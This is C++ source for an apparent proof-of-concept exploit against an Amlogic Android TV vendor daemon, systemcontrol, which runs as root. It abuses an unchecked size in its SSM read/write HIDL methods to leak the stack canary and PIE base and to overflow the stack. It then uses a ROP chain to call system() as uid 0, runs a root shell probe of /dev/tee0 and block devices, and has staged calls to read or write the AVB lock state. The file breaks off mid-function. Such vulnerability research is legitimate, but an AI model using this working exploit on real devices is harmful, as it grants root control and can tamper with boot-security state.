// Tier 2 finding #1 proof-of-concept client.
//
// Target: vendor.amlogic.hardware.systemcontrol@1.1::ISystemControl (root,
//         /vendor/bin/systemcontrol, stock build 15640252 / 15016191).
//
// Two unauthenticated HIDL methods are exercised:
//   Return<int32_t> sysSSMReadNTypes (int32_t index, int32_t size, int32_t offset)
//   Return<int32_t> sysSSMWriteNTypes(int32_t index, int32_t size, int32_t value,
//                                     int32_t offset)
// HIDL transaction codes recovered from the shipped V1.0 proxy helpers:
//   sysSSMReadNTypes  = 0xA9 (169)
//   sysSSMWriteNTypes = 0xAA (170)
// Both methods are virtual on V1_1::BpHwSystemControl; the shipped V1.1 library
// resolves them through its own vtable (runtime slots 181 and 182, see below).
//
// The daemon forwards the caller-controlled `size` unchanged through
// SystemControlHal/SystemControlService into CPQControl::Cpq_SSM{Read,Write}NTypes
// (libpqcontrol), which hand a 4-byte stack local to SSMAction::SSM{Read,Write}NTypes.
// SSMAction only rejects count == 0 and calls __read_chk/__write_chk with
// buflen = -1, so the length is unchecked:
//   * Cpq_SSMWriteNTypes stack frame (push {r4,lr}; sub sp,#16):
//       sp+8  value (4 bytes)   <- &local passed to SSMAction
//       sp+12 stack canary
//       sp+16 saved r4
//       sp+20 saved lr  (return address inside SystemControlHal::sysSSMWriteNTypes
//                        after the `bl 337b8` at 0x2ed16 -> 0x2ed1a | 1)
//     sysSSMWriteNTypes(0,16,0x41414141,0) therefore writes
//     [value][canary][saved r4][saved lr] into /mnt/vendor/param/pq/ssm_data
//     (index 0 resolves to file offset 0). Reading the words back with
//     sysSSMReadNTypes(0,4,off) gives an exact canary + PIE disclosure.
//   * Cpq_SSMReadNTypes stack frame (push {r7,lr}; sub sp,#16):
//       sp+8  local (4 bytes)   <- &local passed to SSMAction
//       sp+12 stack canary
//       sp+16 saved r7
//       sp+20 saved lr
//     sysSSMReadNTypes(0,16,0) reads 16 attacker-staged bytes over local,
//     canary, saved r7 and saved lr. The epilogue checks the canary and then
//     pops {r7, pc}.
//
// Build stages (compile-time, -DSSM_STAGE=N):
//   0  info      : resolve service + vtable only (read-only).
//   1  leak      : DEFAULT, non-destructive. Read the original 16 bytes of
//                  ssm_data with 4-byte reads, call the 16-byte
//                  sysSSMWriteNTypes leak, read the four leaked words, then
//                  restore and verify the original 16 bytes via writeSysfsBin.
//   2  overflow  : separate build. Runs the stage-1 leak, then stages a 16-byte
//                  frame in ssm_data and calls sysSSMReadNTypes(0,16,0).
//                  SSM_OVERFLOW_MODE=1 (default): wrong canary -> the daemon's
//                  __stack_chk_fail aborts system_control.
//                  SSM_OVERFLOW_MODE=2: correct canary + poisoned saved LR
//                  (0x41414141) -> post-epilogue PC control.
//                  After the call the client retries reconnecting and restoring
//                  the original 16 bytes.
//   3  rop       : 136-byte ROP -> system(cmd) as uid 0 (marker file).
//   4  probe     : stage-3 ROP + read-only /dev/tee0 / block reachability probe.
//   5  tee       : 2536-byte ROP -> /dev/tee0 AVB TA READ_LOCK_STATE (read-only).
//   6  teewrite  : same chain, TA_AVB_CMD_WRITE_LOCK_STATE (func=3); locked /
//                  green unit only, explicit approval required.
//
// This source has been compiled offline only. It has NOT been executed on a
// device by its author.

#include <hidl/HidlSupport.h>
#include <hidl/Status.h>
#include <utils/RefBase.h>
#include <utils/StrongPointer.h>

#include <android/log.h>
#include <cerrno>
#include <cstdarg>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <dlfcn.h>
#include <functional>
#include <grp.h>
#include <string>
#include <sys/types.h>
#include <unistd.h>

#include "stage5_payload.h"

using ::android::hardware::hidl_array;
using ::android::hardware::hidl_string;
using ::android::hardware::Return;

#ifndef SSM_STAGE
#define SSM_STAGE 1
#endif

#ifndef SSM_OVERFLOW_MODE
#define SSM_OVERFLOW_MODE 1
#endif

namespace vendor {
namespace amlogic {
namespace hardware {
namespace systemcontrol {
namespace V1_0 {
// On-device enum result type used by the V1.0/V1.1 callback signatures.
enum class Result : int32_t { OK = 0 };
}  // namespace V1_0

namespace V1_1 {
// Minimal stand-in for the generated interface: it only needs to carry the
// exact static getService signature whose mangled name matches the shipped
// symbol in libsysctl_v11.so.
struct ISystemControl : public ::android::RefBase {
    static ::android::sp<ISystemControl> getService(const std::string& serviceName,
                                                    bool getStub);
};
}  // namespace V1_1
}  // namespace systemcontrol
}  // namespace hardware
}  // namespace amlogic
}  // namespace vendor

namespace {

using V1_0Result = ::vendor::amlogic::hardware::systemcontrol::V1_0::Result;

#if SSM_STAGE != 0
constexpr const char* kSsmDataPath = "/mnt/vendor/param/pq/ssm_data";
#endif
constexpr const char* kTag = "SSMPOC";

// Offsets in libsysctl_v11.so (stock build 15640252; identical in 15016191),
// recovered with tools/decode_aps2_vtable.py from the shipped library:
//   - _ZTVN...V1_117BpHwSystemControlE is at vaddr 0x79844, size 1384 bytes.
//   - The object's vptr points 3 slots into that symbol, so the runtime vtable
//     index = symbol-slot - 3 (calibrated against the V1.0 build whose
//     readSysfs symbol-slot 33 appears at runtime slot 30, and against the
//     BnHwSystemControl server stub which dispatches sysSSMReadNTypes via
//     vtable offset 0x2d4 = slot 181 = 184 - 3).
constexpr uintptr_t kVtSymOff = 0x79844;
constexpr uintptr_t kVtSymSize = 1384;
constexpr uintptr_t kOffSsmRead = 0x49480;       // BpHwSystemControl::sysSSMReadNTypes
constexpr uintptr_t kOffSsmWrite = 0x494b0;      // BpHwSystemControl::sysSSMWriteNTypes
constexpr uintptr_t kOffWriteSysfsBin = 0x474c4; // BpHwSystemControl::writeSysfsBin
constexpr uintptr_t kOffGetBootEnv = 0x477e0;    // BpHwSystemControl::getBootEnv
constexpr uintptr_t kOffReadSysfs = 0x47400;     // BpHwSystemControl::readSysfs
constexpr uintptr_t kOffReadSysfsOri = 0x4abc8;  // BpHwSystemControl::readSysfsOri
constexpr int kFallbackReadSlot = 181;
constexpr int kFallbackWriteSlot = 182;
constexpr int kFallbackWriteBinSlot = 32;
constexpr int kFallbackGetEnvSlot = 43;
constexpr int kFallbackReadSysfsSlot = 30;
constexpr int kFallbackReadSysfsOriSlot = 303;

// SystemControlHal::sysSSMWriteNTypes (0x2ed16: bl 337b8) returns to 0x2ed1a.
// The saved LR captured by Cpq_SSMWriteNTypes is a Thumb address, i.e. 0x2ed1b.
#if SSM_STAGE != 0
constexpr uint32_t kSsmWriteSavedLrOffset = 0x2ed1au;
constexpr uint32_t kSentinel = 0x41414141u;
constexpr int32_t kSsmIndex = 0;
#endif

#if SSM_STAGE == 3 || SSM_STAGE == 4
// Stage 3 / 4 ROP chain (systemcontrol stock 15640252; verified against the
// disassembly).
//   pop {r0,r1,r2,r3,r4,r5,r6,pc}          at 0x32ea4 (Thumb byte 0x32ea5)
//   add r0, sp, #0x20 ; blx r3             at 0x2d564 (Thumb byte 0x2d565)
//   system@plt (ARM PLT stub, GOT 0x6f400) at 0x5dd60 (even -> ARM)
constexpr uintptr_t kOffRopPop8 = 0x32ea4;
constexpr uintptr_t kOffRopCall = 0x2d564;
constexpr uintptr_t kOffRopSystemPlt = 0x5dd60;
#if SSM_STAGE == 4
// Stage 4 uses a fresh marker path: a pre-existing stage-3 ssm_rop_proof (which
// already contains ROP_PROOF_OK) must not produce a false ok=1.
constexpr const char* kRopProofPath = "/mnt/vendor/param/pq/ssm_rop_proof_s4";
constexpr const char* kRopProbePath = "/mnt/vendor/param/pq/tee_probe";
constexpr const char* kRopBlkProbePath = "/mnt/vendor/param/pq/blk_probe";
#else
constexpr const char* kRopProofPath = "/mnt/vendor/param/pq/ssm_rop_proof";
#endif
constexpr int kRopCmdOffset = 0x50;

#if SSM_STAGE == 4
// Stage 4: read-only reachability probe executed by /vendor/bin/sh -c as uid 0
// in u:r:system_control:s0. Only shell builtins and /vendor/bin/awk (which is
// labeled vendor_file, so system_control's vendor_file_34_0 execute_no_trans
// allow covers it) can run there. /vendor/bin/{id,ls,dd} are toybox_vendor
// symlinks (vendor_toolbox_exec, denied by SELinux) and printf is a toybox
// applet too, so neither is used.
//
// SELinux allows `write`/`create`/`open` on param_tv_file but NOT `append`, so
// `>> $T` is denied (a live run showed `avc: denied { append } for
// name="tee_probe" ... tclass=file`). The probe therefore accumulates all text
// in the mksh variable S and writes it once with the shell builtin `echo`:
// `echo "$S" > $T` (printf is /system/bin/printf -> toybox, denied).
// Both $T (tee_probe) and $M (ssm_rop_proof_s4) are truncated with `>` at the
// start so stale results cannot be mistaken for a fresh success.
#define SSM_ROP_CMD \
    "P=/mnt/vendor/param/pq; T=$P/tee_probe; M=$P/ssm_rop_proof_s4; : > $T; : > $M; S=\"SECTION p" \
    "robe start\n\";\nS=\"$S$( echo SECTION awk control; /vendor/bin/awk 'BEGIN{print \"awk_probe" \
    "_424242\"}' 2>&1; echo awk_rc=$? )\n\";\nS=\"$S$( echo SECTION attr current; ( IFS= read -r " \
    "A < /proc/self/attr/current; echo attr_read_rc=$?; echo attr_val=$A ) 2>&1 )\n\";\nS=\"$S$( " \
    "echo SECTION tee0 open tests; ( : <>/dev/tee0 ) 2>&1; echo tee_open_rw_rc=$?; ( : >/dev/tee0" \
    " ) 2>&1; echo tee_open_w_rc=$?; ( : < /dev/tee0 ) 2>&1; echo tee_open_r_rc=$? )\n\";\nS=\"$S" \
    "$( echo SECTION block open tests; ( : < /dev/block/by-name/env ) 2>&1; echo blk_env_open_rc=" \
    "$?; ( : < /dev/block/mmcblk0 ) 2>&1; echo blk_disk_open_rc=$?; ( : < /dev/block/by-name/misc" \
    " ) 2>&1; echo blk_misc_open_rc=$?; ( : < /dev/block/by-name/tee ) 2>&1; echo blk_tee_open_rc" \
    "=$?; ( : < /dev/block/by-name/frp ) 2>&1; echo blk_frp_open_rc=$? )\n\";\nS=\"$S$( echo SECT" \
    "ION probe end )\n\";\necho \"$S\" > $T; echo ROP_PROOF_OK > $M"
#else
#define SSM_ROP_CMD "echo ROP_PROOF_OK > /mnt/vendor/param/pq/ssm_rop_proof"
#endif
constexpr const char* kRopCmd = SSM_ROP_CMD;
constexpr int kRopCmdLen = static_cast<int>(sizeof(SSM_ROP_CMD)) - 1;
constexpr int kRopPayloadN = (kRopCmdOffset + kRopCmdLen + 1 + 3) & ~3;
static_assert(kRopPayloadN <= 4096, "ROP payload must fit writeSysfsBin (<= 4096 bytes)");
static_assert((kRopPayloadN & 3) == 0, "ROP payload must be 4-byte aligned");
#if SSM_STAGE == 3
static_assert(kRopPayloadN == 0x88, "stage-3 ROP payload must be 136 bytes");
#endif
constexpr int kBackupWords = kRopPayloadN / 4;  // 34 words
#elif SSM_STAGE == 5 || SSM_STAGE == 6
constexpr int kBackupWords = ssm_stage5::kPayloadWords;  // 634 words = 2536 bytes
#elif SSM_STAGE != 0
constexpr int kBackupWords = 4;
#endif

#if SSM_STAGE == 5 || SSM_STAGE == 6
constexpr const char* kStage5ResultPath = "/mnt/vendor/param/pq/tee_result";
constexpr int kTeeStage = SSM_STAGE;
#if SSM_STAGE == 6
constexpr ssm_stage5::Stage5Mode kTeeMode = ssm_stage5::kModeWriteLockState;
constexpr const char* kTeeTag = "SSM_TEE6";
constexpr const char* kTeeModeName = "write_lock_state";
constexpr const char* kTeeKind = "write";
#else
constexpr ssm_stage5::Stage5Mode kTeeMode = ssm_stage5::kModeReadLockState;
constexpr const char* kTeeTag = "SSM_TEE5";
constexpr const char* kTeeModeName = "read_lock_state";
constexpr const char* kTeeKind = "read";
#endif
#endif

struct Reporter {
    char* buf;
    size_t cap;
    size_t len;
    bool quiet;

    Reporter(char* b, size_t c, bool q = false) : buf(b), cap(c), len(0), quiet(q) {
        if (cap) buf[0] = '\0';
    }

    void add(const char* fmt, ...) __attribute__((format(printf, 2, 3))) {
        if (quiet || len >= cap) return;
        va_list ap;
        va_start(ap, fmt);
        int n = vsnprintf(buf + len, cap - len, fmt, ap);
        va_end(ap);
        if (n > 0) {
            __android_log_print(ANDROID_LOG_INFO, kTag, "%s", buf + len);
            len += static_cast<size_t>(n);
            if (len >= cap) len = cap - 1;
        }
    }
};

std::string read_selinux_context() {
    FILE* f = fopen("/proc/self/attr/current", "re");
    if (f == nullptr) return std::string("unavailable");
    char line[256] = {0};
    if (fgets(line, sizeof(line), f) == nullptr) {
        fclose(f);
        return std::string("unavailable");
    }
    fclose(f);
    size_t n = strcspn(line, "\n");
    return std::string(line, n);
}

// Compute the load base of the module containing `needle` from /proc/self/maps.
// Returns 0 when not found. Used as a cross-check for dladdr().
uintptr_t base_from_maps(const char* needle) {
    FILE* f = fopen("/proc/self/maps", "re");
    if (f == nullptr) return 0;
    char line[512];
    uintptr_t best = 0;
    while (fgets(line, sizeof(line), f) != nullptr) {
        if (strstr(line, needle) == nullptr) continue;
        unsigned long start = 0, end = 0, offset = 0;
        char perms[8] = {0};
        unsigned long inode = 0;
        int consumed = 0;
        if (sscanf(line, "%lx-%lx %7s %lx %*s %lu %n", &start, &end, perms, &offset, &inode,
                   &consumed) < 5) {
            continue;
        }
        uintptr_t base = static_cast<uintptr_t>(start) - static_cast<uintptr_t>(offset);
        if (best == 0 || base < best) best = base;
    }
    fclose(f);
    return best;
}

struct Hal {
    void* self = nullptr;
    Return<int32_t> (*ssm_read)(void*, int32_t, int32_t, int32_t) = nullptr;
    Return<int32_t> (*ssm_write)(void*, int32_t, int32_t, int32_t, int32_t) = nullptr;
    Return<void> (*write_bin)(void*, const hidl_string&,
                              const hidl_array<int, 4096>&, int32_t) = nullptr;
    Return<void> (*get_env)(
        void*, const hidl_string&,
        std::function<void(V1_0Result, const hidl_string&)>) = nullptr;
    Return<void> (*read_sysfs)(
        void*, const hidl_string&,
        std::function<void(V1_0Result, const hidl_string&)>) = nullptr;
    Return<void> (*read_sysfs_ori)(
        void*, const hidl_string&,
        std::function<void(V1_0Result, const hidl_string&)>) = nullptr;
    int read_slot = -1;
    int write_slot = -1;
    int write_bin_slot = -1;
    int get_env_slot = -1;
    int read_sysfs_slot = -1;
    int read_sysfs_ori_slot = -1;
};

// Resolve the V1_1 BpHwSystemControl methods from the proxy object's vtable.
// `raw` is the pointer returned by V1_1::ISystemControl::getService().
// The object vptr is expected in [base + kVtSymOff, base + kVtSymOff + kVtSymSize).
bool resolve_hal(void* raw, uintptr_t base, Reporter& rp, Hal& hal) {
    const uintptr_t vt_start = base + kVtSymOff;
    const uintptr_t vt_end = vt_start + kVtSymSize;
    const uintptr_t targets[6] = {
        base + kOffSsmRead + 1,
        base + kOffSsmWrite + 1,
        base + kOffWriteSysfsBin + 1,
        base + kOffGetBootEnv + 1,
        base + kOffReadSysfs + 1,
        base + kOffReadSysfsOri + 1,
    };
    static const char* const names[6] = {
        "sysSSMReadNTypes", "sysSSMWriteNTypes", "writeSysfsBin", "getBootEnv",
        "readSysfs", "readSysfsOri"};
    int slot[6] = {-1, -1, -1, -1, -1, -1};

    for (int vs = 0; vs < 3; ++vs) {
        uintptr_t vptr =
            *reinterpret_cast<uintptr_t*>(reinterpret_cast<char*>(raw) + vs * 4);
        const bool in_vtable = (vptr >= vt_start && vptr < vt_end);
        rp.add("SSM_VPTR idx=%d ptr=%p in_vtable=%d\n", vs,
               reinterpret_cast<void*>(vptr), in_vtable ? 1 : 0);
        if (!in_vtable) continue;
        uintptr_t* vt = reinterpret_cast<uintptr_t*>(vptr);
        const size_t n = (vt_end - vptr) / sizeof(uintptr_t);
        for (size_t i = 0; i < n; ++i) {
            uintptr_t e = vt[i];
            for (int t = 0; t < 6; ++t) {
                // Only accept entries in the primary (offset-0) vtable: the
                // call passes the same `raw` pointer that getService returned.
                if (vs == 0 && e == targets[t] && slot[t] < 0) {
                    slot[t] = static_cast<int>(i);
                    rp.add("SSM_VTABLE vptr[%d] slot=%zu %s\n", vs, i, names[t]);
                }
            }
        }
    }

    uintptr_t vptr0 = *reinterpret_cast<uintptr_t*>(raw);
    if (vptr0 >= vt_start && vptr0 < vt_end) {
        uintptr_t* vt0 = reinterpret_cast<uintptr_t*>(vptr0);
        const size_t n0 = (vt_end - vptr0) / sizeof(uintptr_t);
        const int fallback[6] = {kFallbackReadSlot, kFallbackWriteSlot,
                                 kFallbackWriteBinSlot, kFallbackGetEnvSlot,
                                 kFallbackReadSysfsSlot, kFallbackReadSysfsOriSlot};
        for (int t = 0; t < 6; ++t) {
            if (slot[t] >= 0) continue;
            int idx = fallback[t];
            if (idx >= 0 && static_cast<size_t>(idx) < n0) {
                uintptr_t e = vt0[idx];
                // Only accept a plausible in-module code pointer
                // (V1.1 .text spans base+0x43fb0 .. base+0x69840).
                if (e > base + 0x40000 && e < base + 0x70000) {
                    slot[t] = idx;
                    rp.add("SSM_VTABLE_FALLBACK vptr[0] slot=%d %s (0x%zx)\n", idx, names[t],
                           static_cast<size_t>(e - base));
                }
            }
        }
        if (slot[0] >= 0) hal.ssm_read = reinterpret_cast<decltype(hal.ssm_read)>(vt0[slot[0]]);
        if (slot[1] >= 0) hal.ssm_write = reinterpret_cast<decltype(hal.ssm_write)>(vt0[slot[1]]);
        if (slot[2] >= 0) hal.write_bin = reinterpret_cast<decltype(hal.write_bin)>(vt0[slot[2]]);
        if (slot[3] >= 0) hal.get_env = reinterpret_cast<decltype(hal.get_env)>(vt0[slot[3]]);
        if (slot[4] >= 0) {
            hal.read_sysfs = reinterpret_cast<decltype(hal.read_sysfs)>(vt0[slot[4]]);
        }
        if (slot[5] >= 0) {
            hal.read_sysfs_ori =
                reinterpret_cast<decltype(hal.read_sysfs_ori)>(vt0[slot[5]]);
        }
    }

    hal.self = raw;
    hal.read_slot = slot[0];
    hal.write_slot = slot[1];
    hal.write_bin_slot = slot[2];
    hal.get_env_slot = slot[3];
    hal.read_sysfs_slot = slot[4];
    hal.read_sysfs_ori_slot = slot[5];
    rp.add("SSM_DISPATCH read_slot=%d write_slot=%d writebin_slot=%d getenv_slot=%d "
           "readsysfs_slot=%d readsysfsori_slot=%d\n",
           slot[0], slot[1], slot[2], slot[3], slot[4], slot[5]);
    return slot[0] >= 0 && slot[1] >= 0 && slot[2] >= 0;
}

#if SSM_STAGE == 0
bool hal_get_env_sanity(const Hal& hal, std::string* out, int* result_code) {
    if (hal.get_env == nullptr) return false;
    std::string value;
    int code = -1;
    bool got = false;
    Return<void> r = hal.get_env(hal.self, hidl_string("ubootenv.var.bootcmd"),
                                 [&](V1_0Result result, const hidl_string& data) {
                                     code = static_cast<int>(result);
                                     value.assign(data.c_str(), data.size());
                                     got = true;
                                 });
    bool ok = r.isOk();
    if (result_code) *result_code = code;
    if (out) *out = value;
    return ok && got;
}
#endif

#if SSM_STAGE != 0
// Build a hidl_array<int,4096> whose low bytes hold `bytes[0..n)`.
void make_byte_array(const uint8_t* bytes, int n, hidl_array<int, 4096>* arr) {
    int* data = arr->data();
    for (int i = 0; i < 4096; ++i) data[i] = 0;
    for (int i = 0; i < n && i < 4096; ++i) data[i] = bytes[i];
}

void words_to_bytes_n(const uint32_t* words, int nwords, uint8_t* bytes) {
    for (int i = 0; i < nwords; ++i) {
        bytes[i * 4 + 0] = static_cast<uint8_t>(words[i] & 0xff);
        bytes[i * 4 + 1] = static_cast<uint8_t>((words[i] >> 8) & 0xff);
        bytes[i * 4 + 2] = static_cast<uint8_t>((words[i] >> 16) & 0xff);
        bytes[i * 4 + 3] = static_cast<uint8_t>((words[i] >> 24) & 0xff);
    }
}

#if SSM_STAGE < 3
void words_to_bytes(const uint32_t words[4], uint8_t bytes[16]) {
    words_to_bytes_n(words, 4, bytes);
}
#endif

// Write n bytes to ssm_data offset 0 through ISystemControl.writeSysfsBin.
// Returns true only if the transport succeeded.
bool hal_write_bytes(const Hal& hal, const uint8_t* bytes, int n) {
    if (hal.write_bin == nullptr) return false;
    hidl_array<int, 4096> arr{};
    make_byte_array(bytes, n, &arr);
    Return<void> r = hal.write_bin(hal.self, hidl_string(kSsmDataPath), arr, n);
    bool ok = r.isOk();
    return ok;
}

bool hal_read_n_words(const Hal& hal, uint32_t* words, int nwords, int base_offset) {
    bool all_ok = true;
    for (int i = 0; i < nwords; ++i) {
        Return<int32_t> r =
            hal.ssm_read(hal.self, kSsmIndex, 4, base_offset + i * 4);
        bool ok = r.isOk();
        int32_t v = r.withDefault(0);
        words[i] = static_cast<uint32_t>(v);
        if (!ok) all_ok = false;
    }
    return all_ok;
}

bool hal_read_words(const Hal& hal, uint32_t words[4], int base_offset) {
    return hal_read_n_words(hal, words, 4, base_offset);
}

bool words_equal_n(const uint32_t* a, const uint32_t* b, int nwords) {
    for (int i = 0; i < nwords; ++i) {
        if (a[i] != b[i]) return false;
    }
    return true;
}

#if SSM_STAGE < 3
bool words_equal(const uint32_t a[4], const uint32_t b[4]) {
    return words_equal_n(a, b, 4);
}
#endif

#if SSM_STAGE == 4 || SSM_STAGE == 5 || SSM_STAGE == 6
bool hal_read_sysfs_string(const Hal& hal, const char* path, std::string* out,
                           int* result_code, bool* got_flag) {
    if (hal.read_sysfs == nullptr || out == nullptr) return false;
    std::string value;
    int code = -1;
    bool got = false;
    Return<void> r = hal.read_sysfs(
        hal.self, hidl_string(path),
        [&](V1_0Result result, const hidl_string& data) {
            code = static_cast<int>(result);
            value.assign(data.c_str(), data.size());
            got = true;
        });
    const bool ok = r.isOk();
    if (result_code) *result_code = code;
    if (got_flag) *got_flag = got;
    *out = value;
    return ok && got;
}

#if SSM_STAGE == 5 || SSM_STAGE == 6
bool hal_read_sysfs_ori_string(const Hal& hal, const char* path, std::string* out,
                               int* result_code, bool* got_flag) {
    if (hal.read_sysfs_ori == nullptr || out == nullptr) return false;
    std::string value;
    int code = -1;
    bool got = false;
    Return<void> r = hal.read_sysfs_ori(
        hal.self, hidl_string(path),
        [&](V1_0Result result, const hidl_string& data) {
            code = static_cast<int>(result);
            value.assign(data.c_str(), data.size());
            got = true;
        });
    const bool ok = r.isOk();
    if (result_code) *result_code = code;
    if (got_flag) *got_flag = got;
    *out = value;
    return ok && got;
}
#endif

std::string sanitize_for_log(const std::string& in, size_t max_len) {
    std::string out;
    const size_t n = in.size() < max_len ? in.size() : max_len;
    out.reserve(n);
    for (size_t i = 0; i < n; ++i) {
        const unsigned char c = static_cast<unsigned char>(in[i]);
        if (c == '\n' || c == '\r') {
            out.push_back('|');
        } else if (c == '\0') {
            out.push_back(' ');
        } else if (c < 0x20 || c == 0x7f) {
            out.push_back('.');
        } else {
            out.push_back(static_cast<char>(c));
        }
    }
    return out;
}

std::string to_hex(const std::string& in, size_t max_bytes) {
    static const char kHex[] = "0123456789abcdef";
    std::string out;
    const size_t n = in.size() < max_bytes ? in.size() : max_bytes;
    out.reserve(n * 2);
    for (size_t i = 0; i < n; ++i) {
        const unsigned char c = static_cast<unsigned char>(in[i]);
        out.push_back(kHex[c >> 4]);
        out.push_back(kHex[c & 0x0f]);
    }
    return out;
}
#endif
#endif

}  // namespace

// Main entry shared by the JNI bridge and the optional standalone binary.
extern "C" int ssm_run(char* out, size_t cap) {
    Reporter rp(out, cap);

    const std::string ctx = read_selinux_context();
    rp.add("SSM_POC stage=%d overflow_mode=%d uid=%d pid=%d\n", SSM_STAGE,
           SSM_OVERFLOW_MODE, static_cast<int>(getuid()), static_cast<int>(getpid()));
    rp.add("SSM_SELINUX %s\n", ctx.c_str());

    // The proxy object is a locally-declared stand-in type whose RefBase
    // layout does not match the real BpHwSystemControl across the JNI
    // boundary: letting a non-null sp<> destruct calls m_ptr->decStrong(this)
    // and faults (observed SIGSEGV in RefBase::decStrong at ssm_run+0x1268).
    // release() empties the sp without decStrong, intentionally leaking one
    // reference for the lifetime of this short-lived process.
    ::android::sp<vendor::amlogic::hardware::systemcontrol::V1_1::ISystemControl> svc_sp =
        vendor::amlogic::hardware::systemcontrol::V1_1::ISystemControl::getService(
            std::string("default"), false);
    auto* svc_raw = svc_sp.release();
    if (svc_raw == nullptr) {
        rp.add("SSM_SERVICE not found (hwservicemanager V1.1 lookup failed)\n");
        rp.add("SSM_RESULT SERVICE=missing\n");
        return 2;
    }
    rp.add("SSM_SERVICE ok handle=%p\n", static_cast<void*>(svc_raw));

    Dl_info info{};
    void* fn = reinterpret_cast<void*>(
        &vendor::amlogic::hardware::systemcontrol::V1_1::ISystemControl::getService);
    const int dl_ok = (dladdr(fn, &info) != 0 && info.dli_fbase != nullptr) ? 1 : 0;
    uintptr_t base = dl_ok ? reinterpret_cast<uintptr_t>(info.dli_fbase) : 0;
    const uintptr_t maps_base = base_from_maps("libsysctl_v11.so");
    if (maps_base != 0 && maps_base != base) {
        rp.add("SSM_LAYOUT dladdr_base=%p maps_base=%p using_maps=1\n",
               reinterpret_cast<void*>(base), reinterpret_cast<void*>(maps_base));
        base = maps_base;
    } else {
        rp.add("SSM_LAYOUT base=%p dl_ok=%d fname=%s\n", reinterpret_cast<void*>(base), dl_ok,
               dl_ok ? info.dli_fname : "?");
    }
    if (base == 0) {
        rp.add("SSM_ABORT module base unresolved\n");
        rp.add("SSM_RESULT LAYOUT=unknown\n");
        return 3;
    }
    rp.add("SSM_VTABLE_RANGE start=%p end=%p\n",
           reinterpret_cast<void*>(base + kVtSymOff),
           reinterpret_cast<void*>(base + kVtSymOff + kVtSymSize));

    Hal hal{};
    const bool resolved = resolve_hal(svc_raw, base, rp, hal);
    if (!resolved) {
        rp.add("SSM_RESULT VTABLE=unexpected\n");
        return 4;
    }

#if SSM_STAGE == 0
    // Stage 0: information only.
    {
        std::string bootcmd;
        int code = -1;
        bool env_ok = hal_get_env_sanity(hal, &bootcmd, &code);
        if (hal.get_env != nullptr) {
            rp.add("SSM_BOOTENV ok=%d result=%d value=\"%s\"\n", env_ok ? 1 : 0, code,
                   bootcmd.c_str());
        } else {
            rp.add("SSM_BOOTENV skipped (getBootEnv slot not resolved)\n");
        }
    }
    rp.add("SSM_RESULT stage=0 ok=1\n");
    return 0;
#else
    // Ground-truth backup of ssm_data[0..kBackupBytes) using only 4-byte reads:
    // count == 4 fits the 4-byte local exactly and never touches the canary.
    // Stage 1/2 back up 16 bytes; stage 3 backs up the full 136-byte ROP span.
    uint32_t backup[kBackupWords];
    for (int i = 0; i < kBackupWords; ++i) {
        Return<int32_t> r = hal.ssm_read(hal.self, kSsmIndex, 4, i * 4);
        const bool ok = r.isOk();
        const int32_t v = r.withDefault(0);
        if (!ok) {
            rp.add("SSM_READ off=%d transport_ok=0\n", i * 4);
            rp.add("SSM_ABORT original-read-failed\n");
            return 5;
        }
        backup[i] = static_cast<uint32_t>(v);
#if SSM_STAGE >= 3
        if (i < 4 || i == kBackupWords - 1)
#endif
        {
            rp.add("SSM_READ off=%d transport_ok=1 value=0x%08x\n", i * 4, backup[i]);
        }
    }

    // ---- Leak: copy the Cpq_SSMWriteNTypes stack frame into ssm_data[0..16) ----
    Return<int32_t> wr = hal.ssm_write(hal.self, kSsmIndex, 16,
                                       static_cast<int32_t>(kSentinel), 0);
    const bool wok = wr.isOk();
    const int32_t wval = wr.withDefault(0);
    rp.add("SSM_LEAK_WRITE transport_ok=%d ret=0x%08x\n", wok ? 1 : 0,
           static_cast<uint32_t>(wval));

    uint32_t leak[4] = {0, 0, 0, 0};
    const bool leak_read_ok = hal_read_words(hal, leak, 0);
    rp.add("SSM_LEAK_RAW read_ok=%d w0=0x%08x w1=0x%08x w2=0x%08x w3=0x%08x\n",
           leak_read_ok ? 1 : 0, leak[0], leak[1], leak[2], leak[3]);

    const uint32_t canary = leak[1];
    const uint32_t saved_r4 = leak[2];
    const uint32_t saved_lr = leak[3];
    const uint32_t lr_clean = saved_lr & ~1u;
    const uint32_t pie_est = lr_clean - kSsmWriteSavedLrOffset;
    const bool sentinel_ok = (leak[0] == kSentinel);
    // The 32-bit PIE base is page-aligned but can sit anywhere in user space
    // (commonly e.g. 0x5xxxxxxx / 0xbxxxxxxx), so only require alignment and a
    // sane non-tiny, non-kernel range - not an upper bound like 0x01000000.
    const bool lr_plausible =
        sentinel_ok && lr_clean > kSsmWriteSavedLrOffset && ((pie_est & 0xfffu) == 0) &&
        pie_est >= 0x10000u && pie_est < 0xf0000000u;
    rp.add("SSM_LEAK canary=0x%08x saved_r4=0x%08x saved_lr=0x%08x pie_base_est=0x%08x "
           "lr_offset=0x%05x sentinel_ok=%d plausible=%d\n",
           canary, saved_r4, saved_lr, pie_est, kSsmWriteSavedLrOffset, sentinel_ok ? 1 : 0,
           lr_plausible ? 1 : 0);

    // ---- Restore the original 16 bytes and verify the round-trip ------------
    // The original bytes differ from the leaked stack frame above, so a
    // matching readback also demonstrates writeSysfsBin's low-byte narrowing.
#if SSM_STAGE == 3 || SSM_STAGE == 4
    // ================= Stage 3: ROP chain -> system(cmd) as uid 0 ============
    // Chain layout (payload offset -> word), verified against the
    // systemcontrol disassembly:
    //   0x00 0                       4-byte local / r0 after Cpq returns
    //   0x04 canary                  stack canary (must match)
    //   0x08 0                       saved r7
    //   0x0c daemon base+0x32ea5     saved lr -> pop {r0..r6,pc} (Thumb)
    //   0x10 0                       popped r0
    //   0x14 0                       popped r1
    //   0x18 0                       popped r2
    //   0x1c daemon base+0x5dd60     popped r3 = system@plt (ARM, GOT 0x6f400)
    //   0x20 0                       popped r4
    //   0x24 0                       popped r5
    //   0x28 0                       popped r6
    //   0x2c daemon base+0x2d565     popped pc = add r0,sp,#0x20 ; blx r3
    //   0x30..0x4f 0                 skipped padding (sp+0x20 from payload+0x30)
    //   0x50 command string + NUL    r0 points here; system(cmd)
    // N = 0x88 (136) for the 54-char command.
    if (!sentinel_ok || !lr_plausible || hal.read_sysfs == nullptr) {
        uint8_t head[16];
        words_to_bytes_n(backup, 4, head);
        hal_write_bytes(hal, head, 16);
        rp.add("SSM_ROP_ABORT precondition failed sentinel_ok=%d plausible=%d "
               "read_sysfs=%d\n",
               sentinel_ok ? 1 : 0, lr_plausible ? 1 : 0,
               hal.read_sysfs != nullptr ? 1 : 0);
